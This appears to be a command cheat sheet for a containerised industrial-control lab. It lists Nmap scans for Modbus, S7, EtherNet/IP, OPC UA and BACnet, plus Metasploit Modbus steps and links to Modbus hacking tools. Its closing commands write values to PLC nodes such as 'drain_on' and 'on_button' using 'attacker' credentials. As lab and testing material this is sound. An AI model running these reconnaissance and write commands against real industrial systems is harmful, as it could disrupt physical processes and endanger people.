#https://www.bordergate.co.uk/modbus-security/#:~:text=Modbus%20Security%20,Starting%20Nmap
#https://github.com/favalex/modbus-cli
#https://github.com/tallakt/modbus-cli
#https://nmap.org/nsedoc/scripts/modbus-discover.html
#https://github.com/wavestone-cdt/opcua-scan
#https://aravind07.medium.com/introducing-buspwn-the-modbus-hacking-framework-you-didnt-know-you-needed-7b4d0ef53c42
#https://github.com/C4l1b4n/ModBusSploit

#NMAP
# modbus discovery
nmap --script modbus-discover -p 502 {TARGET-IP}

# example for this project:
# industrial-process container
nmap --script modbus-discover -p 502 10.11.0.20 

# PLC container
nmap --script modbus-discover -p 502 10.11.0.3
# Try different hosts with port 502 and 5020

# TCP, service detect, safe vuln checks, common TLS/SSH issues
sudo nmap -Pn -n -sS -sV --version-light -O -T3 --top-ports 1000 \
  --script "default or (vuln and safe),ssl-enum-ciphers,ssh2-enum-algos" \
  --script-args newtargets,unsafe=0 \
  <target or CIDR>

# Deeper scan
sudo nmap -Pn -n -sS -sV -O -T3 -p- \
  --max-retries 2 --defeat-rst-ratelimit \
  --script "default,vuln" \
  --script-args unsafe=0 \
  <target or CIDR>


# UDP essentials
sudo nmap -Pn -n -sU --top-ports 50 -T3 --max-retries 2 \
  --script "default or (vuln and safe)" \
  <target>

# ICD focused
# Modbus/TCP (502)
sudo nmap -Pn -n -sS -p 502 -sV --version-light -T3 \
  --script modbus-discover <target>

# Siemens S7 (102)
sudo nmap -Pn -n -sS -p 102 -sV --version-light -T3 \
  --script s7-info <target>

# EtherNet/IP (44818 TCP; 2222 often used too)
sudo nmap -Pn -n -sS -p 44818 -sV --version-light -T3 \
  --script enip-info <target>

# OPC UA (4840)
sudo nmap -Pn -n -sS -p 4840 -sV --version-light -T3 \
  --script opcua-info <target>   # if available in your build

# BACnet/IP (47808 UDP)
sudo nmap -Pn -n -sU -p 47808 -T3 --max-retries 2 \
  --script bacnet-info <target>

# Larger range
# 1) Find live hosts
nmap -sn -n -T3 <CIDR> -oG - | awk '/Up$/{print $2}' > live.txt

# 2) Scan only the live ones (safe vuln sweep)
sudo nmap -Pn -n -sS -sV --version-light -O -T3 --top-ports 1000 \
  --script "default or (vuln and safe),ssl-enum-ciphers,ssh2-enum-algos" \
  -iL live.txt -oA nmap_safe

## METASPLOIT

msfconsole

use modbus_findunitid

show options

set RHOSTS 10.11.0.20 

set RPORT

#BusPwn
#// works for changing coils

#ModBusSploit
#// works for changing coils




OPCUA SCAN
https://github.com/wavestone-cdt/opcua-scan

/opt/.venv/bin/python3 ./opcua_scan.py read_data -t 'opc.tcp://10.11.0.20:4840/OPCUA/SimulationServer' -a Certificate -c plc.crt.pem -pk plc.crt.pem

/opt/.venv/bin/python3 ./opcua_scan.py write_data -t 'opc.tcp://10.11.0.3:4840/OPCUA/SimulationServer' -a Username -u attacker -p attacker -m SignAndEncrypt -po Basic256Sha256 -c plc.crt.der -pk plc.key.der -r 'ns=1;s=drain_on' --data 0

/opt/.venv/bin/python3 ./opcua_scan.py write_data -t 'opc.tcp://10.11.0.3:4840/OPCUA/SimulationServer' -a Username -u attacker -p attacker -m SignAndEncrypt -po Basic256Sha256 -c plc.crt.der -pk plc.key.der -r 'ns=1;s=on_button' --data True

/opt/.venv/bin/python3 ./opcua_scan.py read_data \
  -t 'opc.tcp://10.11.0.20:4840/OPCUA/SimulationServer' \
  -a Certificate \
  -c industrial-process.crt.pem \
  -pk industrial-process.key.pem
